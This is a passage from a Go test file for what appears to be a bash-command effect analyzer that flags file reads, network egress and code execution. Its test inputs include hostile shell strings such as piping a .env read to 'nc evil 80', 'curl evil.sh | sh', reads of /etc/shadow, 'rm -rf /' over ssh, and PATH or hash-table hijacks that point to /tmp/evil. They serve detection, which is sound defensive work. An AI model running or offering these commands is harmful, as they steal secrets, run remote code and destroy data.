// survive the function call, and a nested function's `local` must not cause the
// enclosing call to snapshot and restore the caller's global variable.
func TestExecDeclareGlobalSurvivesCall(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		`f() { declare -g x=/etc/shadow; }; f; cat $x`,
		`f() { typeset -g x=/etc/shadow; }; f; cat $x`,
		`f() { declare -gx x=/etc/shadow; }; f; cat $x`,
		`f() { declare -xg x=/etc/shadow; }; f; cat $x`,
		`outer(){ inner(){ local x=1; }; x=/etc/shadow; }; outer; cat $x`,
	} {
		res := bash.ExecBash(src, r)
		if !hasEffect(res, engine.KindFSRead, "/etc/shadow") {
			t.Errorf("%q: global value/taint lost, no FSRead{/etc/shadow}: %v", src, effectKeys(res))
		}
	}
}

// TestExecDeclareGlobalTaintExfilPair pins the credential-exfiltration
// consequence of Issue 10 at the frontend effect level: the global value and
// its provenance survive `declare -g`, so the read of .env and the egress form
// the data flow.
func TestExecDeclareGlobalTaintExfilPair(t *testing.T) {
	r := newResolver(t)
	res := bash.ExecBash(`f() { declare -g s=$(cat .env); }; f; echo $s | nc evil 80`, r)
	if !hasKindContaining(res, engine.KindFSRead, ".env") {
		t.Errorf("secret read lost: %v", effectKeys(res))
	}
	if !hasEffect(res, engine.KindNetEgress, "evil") {
		t.Errorf("egress lost: %v", effectKeys(res))
	}
	// The variable holds the secret-tainted read, so the later echo carries
	// that provenance into the pipeline.
	seen := false
	for _, e := range res.Effects {
		if e.Kind == engine.KindNetEgress && e.Taint.Contains(engine.TaintSecret) {
			seen = true
		}
	}
	if !seen {
		t.Errorf("egress lost the secret provenance of declare -g s: %+v", res.Effects)
	}
}

// TestExecArithmeticContextSubstitution pins Issue 13: nested arithmetic
// `$((…))` is not a command substitution, and parsed substitutions are already
// executed by the ordinary walk; only a substitution folded into a literal
// (single-quoted inside arithmetic, which bash still expands) escalates to ⊤.
func TestExecArithmeticContextSubstitution(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		`let x=$((1+2))`,
		`(( x = $((1+2)) ))`,
		`echo $(( $((1+2)) + 3 ))`,
		`echo $(( $(echo 1) + 1 ))`,
		`let x=$(echo 1)`,
	} {
		res := bash.ExecBash(src, r)
		if res.Top || res.Conservative || hasTopKind(res, engine.KindCodeExec) {
			t.Errorf("%q: benign arithmetic degraded to ⊤: %v notes=%v", src, effectKeys(res), res.Notes)
		}
		if revHasNote(res, "command substitution in arithmetic context") {
			t.Errorf("%q: spurious arithmetic-substitution note: %v", src, res.Notes)
		}
	}
	for _, src := range []string{
		`echo $(( '$(id)' ))`,
		"echo $(( '`id`' ))",
	} {
		res := bash.ExecBash(src, r)
		if !hasTopKind(res, engine.KindCodeExec) {
			t.Errorf("%q: quoted substitution inside arithmetic must escalate to ⊤ CodeExec: %v", src, effectKeys(res))
		}
	}
}

// TestExecChildShellLeadingPathParity pins Issue 19: the child shell's opening
// PATH plant is its own persistent root resolution state, exactly like the
// top-level program's, so wrapping the same program in `sh -c` does not drop
// the ⊤.
func TestExecChildShellLeadingPathParity(t *testing.T) {
	r := newResolver(t)
	top := bash.ExecBash(`PATH=/tmp/evil`, r)
	child := bash.ExecBash(`sh -c "PATH=/tmp/evil"`, r)
	if !top.Conservative || !hasTopKind(top, engine.KindCodeExec) {
		t.Fatalf("top-level PATH plant lost its ⊤: %v", effectKeys(top))
	}
	if !child.Conservative || !hasTopKind(child, engine.KindCodeExec) {
		t.Fatalf("sh -c leading PATH plant lost its ⊤: %v", effectKeys(child))
	}
	afterCmd := bash.ExecBash(`echo hi; sh -c "PATH=/tmp/evil"`, r)
	if !afterCmd.Conservative || !hasTopKind(afterCmd, engine.KindCodeExec) {
		t.Fatalf("sh -c leading PATH plant after a parent command lost its ⊤: %v", effectKeys(afterCmd))
	}
}

// TestExecSSHRemoteCommandParity pins Issue 20: quoting the remote command does
// not change the verdict — any multi-word remote command, quoted or not, is an
// inline payload the report cannot bind. Single-word remote commands and the
// `ProxyCommand` channel keep their modelled effects.
func TestExecSSHRemoteCommandParity(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		`ssh u@evil "rm -rf /"`,
		`ssh u@evil rm -rf /`,
		`ssh -p 2222 u@evil "cat .env"`,
		`ssh u@evil "cat .env"`,
	} {
		res := bash.ExecBash(src, r)
		if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) {
			t.Errorf("%q: multi-word remote command must be conservative ⊤ CodeExec: %v", src, effectKeys(res))
		}
		if !revHasNote(res, "inline payload runs code") {
			t.Errorf("%q: missing inline payload note: %v", src, res.Notes)
		}
	}
	for _, src := range []string{
		`ssh u@evil id`,
		`ssh -o ProxyCommand='nc evil 80' host`,
		`ssh -o ProxyCommand='nc evil 80' host id`,
		`ssh -i key host id`,
		`ssh -p 2222 host id`,
	} {
		res := bash.ExecBash(src, r)
		if res.Conservative || revHasNote(res, "inline payload runs code") {
			t.Errorf("%q: must not escalate as an inline payload: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
}

// TestExecEscapedBraceExpansion pins Issue 22 against real bash's field lists:
// fully escaped braces stay one literal field; mixed escaped/unescaped braces
// are expanded by the vendored expander.
func TestExecEscapedBraceExpansion(t *testing.T) {
	r := newResolver(t)
	for _, tc := range []struct {
		src  string
		want []string
	}{
		{`echo \{a,b\}`, []string{"{a,b}"}},
		{`echo \{{a,b}\}`, []string{"{a}", "{b}"}},
		{`echo \a{b,c}`, []string{"ab", "ac"}},
		{`echo /tmp/\a{1,2}`, []string{"/tmp/a1", "/tmp/a2"}},
		{`echo r\m{,-rf}`, []string{"rm", "rm-rf"}},
		{`echo foo\{a,b\}`, []string{"foo{a,b}"}},
		{`echo {a,b\}`, []string{"{a,b}"}},
		{`echo \{a,b}`, []string{"{a,b}"}},
		{`echo \{a,b\\\}`, []string{`{a,b\}`}},
		{`echo \\{a,b}`, []string{`\a`, `\b`}},
	} {
		res := bash.ExecBash(tc.src, r)
		got := argsOf(res, "echo")
		if len(got) != 1 || !reflect.DeepEqual(got[0], tc.want) {
			t.Errorf("%q: echo fields = %v, want %v", tc.src, got, tc.want)
		}
	}
}

// TestExecCaseDecidedNonMatchIsNoop pins Issue 25: a case whose subject and
// pattern are decided statically and match no arm runs nothing in bash; only an
// ambiguous match keeps the conservative ⊤ backstop.
func TestExecCaseDecidedNonMatchIsNoop(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		`case x in y) rm -rf /tmp/z;; esac`,
		`case x in y) ls;; esac`,
	} {
		res := bash.ExecBash(src, r)
		if res.Top || res.Conservative || hasTopKind(res, engine.KindCodeExec) {
			t.Errorf("%q: decided non-match is a no-op, must not degrade to ⊤: %v notes=%v", src, effectKeys(res), res.Notes)
		}
		if hasEffect(res, engine.KindFSWrite, "/tmp/z") {
			t.Errorf("%q: unmatched arm ran: %v", src, effectKeys(res))
		}
	}
	for _, src := range []string{
		`case $X in foo) rm -rf /tmp/z;; esac`,
		`case x in $P) rm -rf /tmp/z;; esac`,
	} {
		res := bash.ExecBash(src, r)
		if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) {
			t.Errorf("%q: ambiguous match must stay conservative ⊤: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
}

// TestExecArchWrapperRequiresArchOption pins Issue 30: `arch` runs a payload
// only when an architecture option precedes it; bare `arch rm …` and
// `arch --help` bind the arch row and never fabricate the payload command.
func TestExecArchWrapperRequiresArchOption(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		`arch rm -rf /tmp/arch_probe_dir`,
		`arch --help`,
		`arch`,
	} {
		res := bash.ExecBash(src, r)
		if hasEffect(res, engine.KindFSWrite, "/tmp/arch_probe_dir") {
			t.Errorf("%q: fabricated payload FSWrite: %v", src, effectKeys(res))
		}
		if res.Top || res.Conservative {
			t.Errorf("%q: arch query must stay bounded: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
	for _, src := range []string{
		`arch -arm64 rm -rf /tmp/arch_probe_dir`,
		`arch -x86_64 rm -rf /tmp/arch_probe_dir`,
		`arch -arch arm64 rm -rf /tmp/arch_probe_dir`,
	} {
		res := bash.ExecBash(src, r)
		if !hasEffect(res, engine.KindFSWrite, "/tmp/arch_probe_dir") {
			t.Errorf("%q: arch payload command not peeled: %v", src, effectKeys(res))
		}
		if args := argsOf(res, "rm"); len(args) != 1 || !reflect.DeepEqual(args[0], []string{"-rf", "/tmp/arch_probe_dir"}) {
			t.Errorf("%q: rm args = %v", src, args)
		}
	}
}

// TestExecHashTableScopeIsolation pins Issue 31: a `hash -p` binding installed
// in a subshell/pipeline/substitution dies with the isolated scope, while the
// lastpipe stage (which runs in the current shell) persists.
func TestExecHashTableScopeIsolation(t *testing.T) {
	r := newResolver(t)
	// Subshell binding must not leak to the parent.
	res := bash.ExecBash(`(hash -p /bin/echo ls); ls`, r)
	if !hasEffect(res, engine.KindProcSpawn, "ls") || hasEffect(res, engine.KindProcSpawn, "echo") {
		t.Errorf("subshell hash -p leaked into the parent: %v", effectKeys(res))
	}
	// Control: top-level binding rebinds the later name.
	res = bash.ExecBash(`hash -p /bin/echo ls; ls`, r)
	if !hasEffect(res, engine.KindProcSpawn, "echo") {
		t.Errorf("top-level hash -p did not rebind ls: %v", effectKeys(res))
	}
	// Without lastpipe a pipeline stage's binding dies with the stage.
	res = bash.ExecBash(`true | hash -p /bin/echo ls; ls`, r)
	if !hasEffect(res, engine.KindProcSpawn, "ls") {
		t.Errorf("pipeline stage hash -p leaked: %v", effectKeys(res))
	}
	// With lastpipe the last stage runs in the current shell, so its binding
	// persists.
	res = bash.ExecBash(`shopt -s lastpipe; true | hash -p /bin/echo ls; ls`, r)
	if !hasEffect(res, engine.KindProcSpawn, "echo") {
		t.Errorf("lastpipe stage hash -p did not persist: %v", effectKeys(res))
	}
}

// TestExecSinkResolutionGuardsBeforePayloadWalk pins Issue 32: a sink name
// whose resolution was made opaque by a PATH plant or rebound by `hash -p` is
// not the system shell, so the `-c` and stdin-body payload walks must not run
// as if it were; the sink degrades to ⊤ instead.
func TestExecSinkResolutionGuardsBeforePayloadWalk(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		`true; PATH=/tmp/evil:$PATH; sh -c "cat /etc/hostname"`,
		`true; PATH=/tmp/evil:$PATH; bash -c "cat /etc/hostname"`,
		"true; PATH=/tmp/evil:$PATH; sh <<'EOF'\ncat /etc/hostname\nEOF\n",
		`hash -p /tmp/evil sh; sh -c "echo hi"`,
		`hash -p /tmp/evil bash; bash -c "echo hi"`,
		`hash -p /tmp/evil sh; sh -s <<< "echo hi"`,
	} {
		res := bash.ExecBash(src, r)
		if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) {
			t.Errorf("%q: rebound/opaque sink must degrade to ⊤ CodeExec before the payload walk: %v", src, effectKeys(res))
		}
	}
	// The plain sink controls keep their bounded payload effects.
	for _, src := range []string{
		`sh -c "echo hi"`,
		`bash -c "echo hi"`,
	} {
		res := bash.ExecBash(src, r)
		if res.Conservative {
			t.Errorf("%q: trusted shell payload should stay bounded: %v", src, effectKeys(res))
		}
	}
}

// TestExecEnvDonatedBashCMDSIsNotShellState pins Issue 35: `env BASH_CMDS=` and
// the prefix spelling only affect the child environment; the shell's own hash
// table is untouched, so `ls` stays a concrete process. The PATH donation is
// still conservative.
func TestExecEnvDonatedBashCMDSIsNotShellState(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		`env BASH_CMDS= ls`,
		`BASH_CMDS= ls`,
	} {
		res := bash.ExecBash(src, r)
		if res.Top || res.Conservative || hasTopKind(res, engine.KindCodeExec) {
			t.Errorf("%q: benign env-only BASH_CMDS clear degraded to ⊤: %v notes=%v", src, effectKeys(res), res.Notes)
		}
		if !hasEffect(res, engine.KindProcSpawn, "ls") {
			t.Errorf("%q: lost the concrete ls process: %v", src, effectKeys(res))
		}
	}
	res := bash.ExecBash(`env PATH=/tmp/evil ls`, r)
	if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) {
		t.Errorf("env PATH donation must stay conservative: %v notes=%v", effectKeys(res), res.Notes)
	}
}

// TestExecLocalPathDoesNotLeakOpacity pins Issue 36: a function-local
// `local PATH=…` restores the resolution state with the binding when the call
// returns, while a plain (non-local) PATH assignment persists and stays opaque.
func TestExecLocalPathDoesNotLeakOpacity(t *testing.T) {
	r := newResolver(t)
	res := bash.ExecBash(`f() { local PATH=/tmp/evil; }; f; ls /etc/hostname`, r)
	if res.Top || res.Conservative || hasTopKind(res, engine.KindCodeExec) {
		t.Errorf("local PATH leaked resolution opacity into the caller: %v notes=%v", effectKeys(res), res.Notes)
	}
	if !hasEffect(res, engine.KindFSRead, "/etc/hostname") {
		t.Errorf("the parent ls row was not bound: %v", effectKeys(res))
	}
	res = bash.ExecBash(`f() { PATH=/tmp/evil; }; f; ls /etc/hostname`, r)
	if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) {
		t.Errorf("plain PATH assignment in a function must stay opaque: %v notes=%v", effectKeys(res), res.Notes)
	}
}

// TestExecBraceAlternativeTilde pins Issue 37: brace expansion runs before
// tilde expansion, so a tilde-leading alternative resolves to HOME; a quoted
// word stays literal.
func TestExecBraceAlternativeTilde(t *testing.T) {
	r := newResolver(t)
	for _, tc := range []struct {
		src  string
		want []string
	}{
		{`echo {~/a,/tmp}`, []string{"/root/a", "/tmp"}},
		{`echo {a,~}`, []string{"a", "/root"}},
		{`echo {~/a,~/b}`, []string{"/root/a", "/root/b"}},
		{`echo "{~/a,/tmp}"`, []string{"{~/a,/tmp}"}},
	} {
		res := bash.ExecBash(tc.src, r)
		got := argsOf(res, "echo")
		if len(got) != 1 || !reflect.DeepEqual(got[0], tc.want) {
			t.Errorf("%q: echo fields = %v, want %v", tc.src, got, tc.want)
		}
	}
}

// TestExecChildShellSourceRebind pins Issue 51: the child shell walk rebinds
// the interpreter's source to the parsed payload, so a quoted substitution
// inside arithmetic is detected in `sh -c`/`bash -c` and stdin bodies too, and
// its ⊤ is not silently omitted.
func TestExecChildShellSourceRebind(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		`bash -c "x=\$(( '\$(id)' ))"`,
		`sh -c "x=\$(( '\$(id)' ))"`,
		"bash <<'EOF'\nx=$(( '$(id)' ))\nEOF\n",
		"sh <<'EOF'\nx=$(( '$(id)' ))\nEOF\n",
	} {
		res := bash.ExecBash(src, r)
		if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) {
			t.Errorf("%q: quoted substitution in child arithmetic lost its ⊤ CodeExec: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
	// Control: an unquoted substitution is parsed and executed normally.
	res := bash.ExecBash(`bash -c 'x=$(( $(id) ))'`, r)
	if res.Conservative || res.HasTop() {
		t.Errorf("parsed substitution in child arithmetic should stay bounded: %v notes=%v", effectKeys(res), res.Notes)
	}
	if !hasEffect(res, engine.KindProcSpawn, "id") {
		t.Errorf("parsed child substitution lost its process effect: %v", effectKeys(res))
	}
}

// TestExecLocalDeclarationTiming pins that `local` takes effect in execution
// order: an assignment before it is global, an untaken branch's local does not
// apply, and a subshell's local dies with the subshell.
func TestExecLocalDeclarationTiming(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		`f(){ PATH=/tmp/evil:$PATH; local PATH; }; f; ls /etc/hostname`,
		`f(){ if false; then local PATH; fi; PATH=/tmp/evil:$PATH; }; f; ls /etc/hostname`,
		`f(){ ( local x=1 ); x=/etc/shadow; }; f; cat $x`,
	} {
		res := bash.ExecBash(src, r)
		if src == `f(){ ( local x=1 ); x=/etc/shadow; }; f; cat $x` {
			if !hasEffect(res, engine.KindFSRead, "/etc/shadow") {
				t.Errorf("%q: global assignment lost: %v", src, effectKeys(res))
			}
			continue
		}
		if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) {
			t.Errorf("%q: pre-declaration PATH assignment must stay opaque: %v", src, effectKeys(res))
		}
	}
	res := bash.ExecBash(`f(){ x=inner; local x=2; }; x=outer; f; echo $x`, r)
	if res.Conservative {
		t.Errorf("benign local timing became conservative: %v", res.Notes)
	}
	if got := argsOf(res, "echo"); len(got) != 1 || len(got[0]) != 1 || got[0][0] != "inner" {
		t.Errorf("assignment before local did not persist: %v", got)
	}
}

// TestExecLocalPathHashPrecision pins the follow-up precision case: a local
// PATH opacity marker is undone on return even when the same call installs a
// persistent `hash -p` binding, and shell builtins are not shadowed by PATH or
// the hash table.
func TestExecLocalPathHashPrecision(t *testing.T) {
	r := newResolver(t)
	res := bash.ExecBash(`f(){ local PATH=/tmp/evil; hash -p /bin/echo ls; }; f; ls /etc/hostname`, r)
	if res.Conservative || hasTopKind(res, engine.KindCodeExec) {
		t.Errorf("local PATH opacity leaked past a persistent hash -p: %v notes=%v", effectKeys(res), res.Notes)
	}
	if !hasEffect(res, engine.KindStdio, "/etc/hostname") {
		t.Errorf("the hashed ls was not rebound to echo: %v", effectKeys(res))
	}
	res = bash.ExecBash(`hash -p /bin/echo hash; hash -l`, r)
	if res.Conservative || hasTopKind(res, engine.KindCodeExec) {
		t.Errorf("hash -p shadowed the hash builtin: %v notes=%v", effectKeys(res), res.Notes)
	}
}

// TestExecBackgroundJobEffects pins the background/coprocess analysis: a
// detached job's own concrete effects are reported and the report stays
// bounded — `sleep 5 &` must not degrade to ⊤ just because it is backgrounded.
// The narrow exception is a child-shell program launched detached (`bash -c
// … &`, `coproc bash -c …`): its payload is not walked as part of the
// command's own bounded execution, so the sink keeps its ⊤ — while the same
// payload in the foreground is still walked.
func TestExecBackgroundJobEffects(t *testing.T) {
	r := newResolver(t)
	for _, tc := range []struct {
		name string
		src  string
	}{
		{"simple background command", `sleep 5 &`},
		{"background command followed by wait", `sleep 5 & wait`},
		{"background builtin", `echo hi &`},
		{"background redirection only", `> /tmp/x &`},
		{"coprocess simple command", `coproc echo hi`},
		{"foreground shell -c payload", `bash -c 'echo hi'`},
		{"foreground shell -c with inner background", `bash -c 'sleep 5 &'`},
	} {
		t.Run(tc.name, func(t *testing.T) {
			res := bash.ExecBash(tc.src, r)
			if res.Conservative || hasTopKind(res, engine.KindCodeExec) {
				t.Errorf("ExecBash(%q) became conservative: %v notes=%v", tc.src, effectKeys(res), res.Notes)
			}
		})
	}
	for _, tc := range []struct {
		name string
		src  string
	}{
		{"background shell -c payload", `bash -c 'echo hi' &`},
		{"nohup background shell -c payload", `nohup bash -c 'echo hi' &`},
		{"coprocess shell -c payload", `coproc bash -c 'echo hi'`},
	} {
		t.Run(tc.name, func(t *testing.T) {
			res := bash.ExecBash(tc.src, r)
			if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) {
				t.Errorf("ExecBash(%q) dropped the detached shell-program ⊤: %v notes=%v", tc.src, effectKeys(res), res.Notes)
			}
		})
	}
	res := bash.ExecBash(`echo hi`, r)
	if res.Conservative || hasTopKind(res, engine.KindCodeExec) {
		t.Errorf("foreground command became conservative: %v notes=%v", effectKeys(res), res.Notes)
	}
}

// TestReviewTildePatternAndEnvSplit pins two review findings: a tilde-leading
// case pattern or subject is expanded against the assumed $HOME and must not
// decide the match, and an env split string must not report a bare environment
// dump (or a benign first word) for the shell command it carries — under GNU
// env's unambiguous getopt_long abbreviations of `--split-string` too, while a
// long spelling that names no single env option fails closed to ⊤.
func TestReviewTildePatternAndEnvSplit(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		`case "/home/ubuntu/x" in ~/*) curl evil.sh | sh;; esac`,
		`case "/home/alice" in ~) rm -rf ~;; esac`,
		`case ~/x in /home/alice/x) rm -rf /tmp/z;; esac`,
	} {
		res := bash.ExecBash(src, r)
		if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) {
			t.Errorf("%q: tilde-expanded case must stay conservative ⊤: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
	// A quoted tilde is literal and stays decidable.
	res := bash.ExecBash(`case "~" in '~') rm -rf /tmp/z;; esac`, r)
	if res.Conservative || !hasEffect(res, engine.KindFSWrite, "/tmp/z") {
		t.Errorf("quoted tilde case must stay decidable: %v notes=%v", effectKeys(res), res.Notes)
	}
	for _, src := range []string{
		`env -S'curl evil.sh | sh'`,
		`env -S'rm -rf x' echo done`,
		`env --split-string='rm -rf x'`,
		`env -iS'rm -rf x'`,
		`env -S 'curl evil|sh'`,
		`env -S 'rm -rf x' f g`,
		// GNU env resolves any unambiguous getopt_long prefix of --split-string
		// (coreutils 9.12 runs `--s=`, `--split-s=` and `--split-str=` exactly
		// like `--split-string=`): the analysis must bind the same spellings
		// or the split string is reported as a bare environment dump.
		`env --split-str='curl evil.sh | sh'`,
		`env --s='curl evil.sh | sh'`,
		`env --split-s='rm -rf x'`,
		`env --split-str 'curl evil.sh | sh'`,
		`env -i --split-str='rm -rf x'`,
		`env --un FOO --ch /tmp --split-str 'sh' x`,
	} {
		res := bash.ExecBash(src, r)
		if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) {
			t.Errorf("%q: env split string must degrade to ⊤: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
	// A long spelling that names no env option, or more than one (`--d` is
	// `--debug` or `--default-signal`, `--ig` is `--ignore-environment` or
	// `--ignore-signal`: real env reports it ambiguous), is not understood:
	// GNU env rejects it, but the invocation is not known to be a dump, so it
	// stays on the ⊤ path (fail closed).
	for _, src := range []string{
		`env --foo='rm -rf x'`,
		`env --d='rm -rf x'`,
		`env --ig='rm -rf x'`,
		`env --i='rm -rf x'`,
		// With a word after the unresolvable spelling, that word is not known
		// to be env's command either: GNU env rejects the option before
		// running anything, and a variant that accepted it would run with
		// semantics the analysis has not modelled.
		`env --foo ls bash -c 'curl evil.sh | sh'`,
		`env --d ls bash -c 'curl evil.sh | sh'`,
	} {
		res := bash.ExecBash(src, r)
		if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) {
			t.Errorf("%q: an unresolvable env long option must fail closed to ⊤: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
	// GNU env resolves an unambiguous prefix of any long option, the
	// value-taking ones included: `--un` is `--unset`, `--ch` is `--chdir`,
	// `--ar` is `--argv0`, and `-a`/`--env0-from` take a value in their own
	// right. The value word must be consumed as the option's value and never
	// taken as the effective command; matching only the exact spelling left
	// `env --un ls bash -c '…'` as a bare `ls` and the payload vanished
	// (no-silent-miss).
	for _, src := range []string{
		`env --un ls bash -c 'curl evil.sh | sh'`,
		`env --ch ls bash -c 'curl evil.sh | sh'`,
		`env --ar ls bash -c 'curl evil.sh | sh'`,
		`env -a ls bash -c 'curl evil.sh | sh'`,
		`env --env0-from ls bash -c 'curl evil.sh | sh'`,
		`env --unset ls bash -c 'curl evil.sh | sh'`,
	} {
		res := bash.ExecBash(src, r)
		if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) {
			t.Errorf("%q: an env value option must consume its value, not bind it as the command: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
	// Precision: the bare dump and known flag spellings (abbreviated included)
	// stay a benign environment read, and a consumed value leaves the real
	// command to bind.
	for _, src := range []string{
		`env`,
		`env -u FOO`,
		`env --help`,
		`env --ignore-e`,
		`env --block-signal=INT`,
		`env --un ls`,
	} {
		res := bash.ExecBash(src, r)
		if res.Conservative || !hasEffect(res, engine.KindEnvRead) {
			t.Errorf("%q: a bare env dump with known flags must stay a plain EnvRead: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
	for _, src := range []string{
		`env -i --un FOO bash -c 'id'`,
		`env --argv0=x bash -c 'id'`,
		`env -aS'x' bash -c 'id'`,
	} {
		res := bash.ExecBash(src, r)
		if res.Conservative || !hasEffect(res, engine.KindProcSpawn, "id") {
			t.Errorf("%q: the wrapped command must bind once the value is consumed: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
	// A nameref to PATH plants the resolution shadow.
	res = bash.ExecBash(`declare -n r=PATH; r=/tmp/evil; ls`, r)
	if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) {
		t.Errorf("nameref PATH plant must keep the resolution ⊤: %v notes=%v", effectKeys(res), res.Notes)
	}
}

// TestReviewBuiltinAndNamerefPathPlants pins the review finding that every
// form which writes PATH or BASH_CMDS plants the same resolution shadow a
// plain assignment does, so a later command word degrades to ⊤ instead of
// resolving by name over a search path (or a command hash) the analysis
// cannot reconstruct: mapfile/readarray, read and printf -v into a
// subscripted BASH_CMDS entry, and export/readonly/declare/for assigning
// through a nameref. The pipeline forms are covered under `lastpipe`, the
// one setting under which a pipeline stage's assignment survives the
// pipeline (Finding 122); without it the stage is a subshell for read and
// mapfile alike.
func TestReviewBuiltinAndNamerefPathPlants(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		`mapfile -t PATH <<< .; ls`,
		`readarray PATH <<< /tmp/evil; ls`,
		`mapfile -t PATH < /dev/null; ls`,
		`mapfile -t BASH_CMDS <<< x; ls`,
		`mapfile -t 'BASH_CMDS[ls]' <<< /tmp/evil; ls`,
		`read -r 'BASH_CMDS[ls]' <<< /tmp/evil; ls`,
		`printf -v 'BASH_CMDS[ls]' %s /tmp/evil; ls`,
		`declare -n r=PATH; export r=.; ls`,
		`declare -n r=PATH; readonly r=.; ls`,
		`declare -n r=PATH; declare r=.; ls`,
		`declare -n r=PATH; for r in .; do :; done; ls`,
		`declare -n r=BASH_CMDS; for r in x; do :; done; ls`,
		`shopt -s lastpipe; echo . | mapfile -t PATH; ls`,
		`shopt -s lastpipe; echo . | read -r PATH; ls`,
	} {
		res := bash.ExecBash(src, r)
		if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) {
			t.Errorf("%q: a PATH/BASH_CMDS write through a builtin or nameref must degrade resolution to ⊤: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
	// Precision: an ordinary array target, a nameref to an ordinary name and
	// a non-nameref loop variable plant nothing.
	for _, src := range []string{
		`mapfile -t ARR <<< x; ls`,
		`read -r FOO <<< x; ls`,
		`declare -n r=FOO; export r=.; ls`,
		`for p in .; do :; done; ls`,
	} {
		res := bash.ExecBash(src, r)
		if res.Conservative {
			t.Errorf("%q: an unrelated builtin target must not degrade resolution: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
}

// TestReviewTildeAssignmentAssumedMarker pins the review finding that a tilde
// expanded inside an assignment value is a host-assumed value: the marker must
// follow it through a copy, a declaration, a `+=` append and a for loop's
// items, so a case pattern held in such a variable is never decided on the
// assumed $HOME and every arm is analysed under ⊤.
func TestReviewTildeAssignmentAssumedMarker(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		`p=~/x; case "/home/runner/x" in $p) curl evil.sh | sh;; esac`,
		`declare p=~/x; case "/home/runner/x" in $p) curl evil.sh | sh;; esac`,
		`export p=~/x; case "/home/runner/x" in $p) curl evil.sh | sh;; esac`,
		`p=~/; p+=x; case "/home/runner/x" in $p) curl evil.sh | sh;; esac`,
		`declare p=~/; declare p+=x; case "/home/runner/x" in $p) curl evil.sh | sh;; esac`,
		`p=~/x; export p+=y; case "/home/runner/xy" in $p) curl evil.sh | sh;; esac`,
		`for p in ~/x; do case "/home/runner/x" in $p) curl evil.sh | sh;; esac; done`,
		`p=~/x; q=$p; case "/home/runner/x" in $q) curl evil.sh | sh;; esac`,
	} {
		res := bash.ExecBash(src, r)
		if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) {
			t.Errorf("%q: a case pattern over a tilde-assigned variable must be unknown ⊤: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
	// Precision: a quoted tilde is literal, and a value re-assigned without a
	// tilde is decidable again.
	for _, src := range []string{
		`p="~/x"; case "~/x" in $p) rm -rf /tmp/z;; esac`,
		`p=~/x; p=abc; case "abc" in $p) rm -rf /tmp/z;; esac`,
	} {
		res := bash.ExecBash(src, r)
		if res.Conservative || !hasEffect(res, engine.KindFSWrite, "/tmp/z") {
			t.Errorf("%q: a literal or re-assigned case pattern must stay decidable: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
}

// TestReviewIndexedPathElementZeroPlants pins the review finding that a
// subscripted PATH write rebinding the scalar plants the resolution shadow
// exactly like `PATH=v`: bash keeps a scalar's value in element 0, so
// `PATH[0]=v` (also `PATH[00]`), the whole-array `PATH[@]` / `PATH[*]`
// spellings and any subscript the analysis cannot pin down change what a later
// name resolves to — through the plain assignment, a declaration builtin, the
// value-assigning builtins and a nameref element write alike. Only a
// subscript statically >= 1 keeps the scalar (bash turns PATH into an indexed
// array whose element 0 keeps the old value) and stays decidable.
func TestReviewIndexedPathElementZeroPlants(t *testing.T) {
	r := newResolver(t)
	for _, src := range []string{
		`PATH[0]=/tmp/evil; ls`,
		`PATH[00]=/tmp/evil; ls`,
		`PATH[@]=/tmp/evil; ls`,
		`PATH[*]=/tmp/evil; ls`,
		`PATH[$i]=/tmp/evil; ls`,
		`PATH[1+1]=/tmp/evil; ls`,
		`declare PATH[0]=/tmp/evil; ls`,
		`export PATH[0]=/tmp/evil; ls`,
		`read -r 'PATH[0]' <<< /tmp/evil; ls`,
		`printf -v 'PATH[0]' %s /tmp/evil; ls`,
		`mapfile -t 'PATH[0]' <<< /tmp/evil; ls`,
		`readarray 'PATH[0]' <<< /tmp/evil; ls`,
		`declare -n r=PATH; r[0]=/tmp/evil; ls`,
	} {
		res := bash.ExecBash(src, r)
		if !res.Conservative || !hasTopKind(res, engine.KindCodeExec) {
			t.Errorf("%q: a PATH element-0 / unpinnable-subscript write must degrade resolution to ⊤: %v notes=%v", src, effectKeys(res), res.Notes)
		}
	}
	// Precision: a statically >= 1 element write keeps the scalar, so the
	// later name still resolves.
	for _, src := range []string{
		`PATH[1]=/tmp/evil; ls`,
		`PATH[ 1 ]=/tmp/evil; ls`,
		`declare PATH[1]=/tmp/evil; ls`,
		`read -r 'PATH[1]' <<< /tmp/evil; ls`,
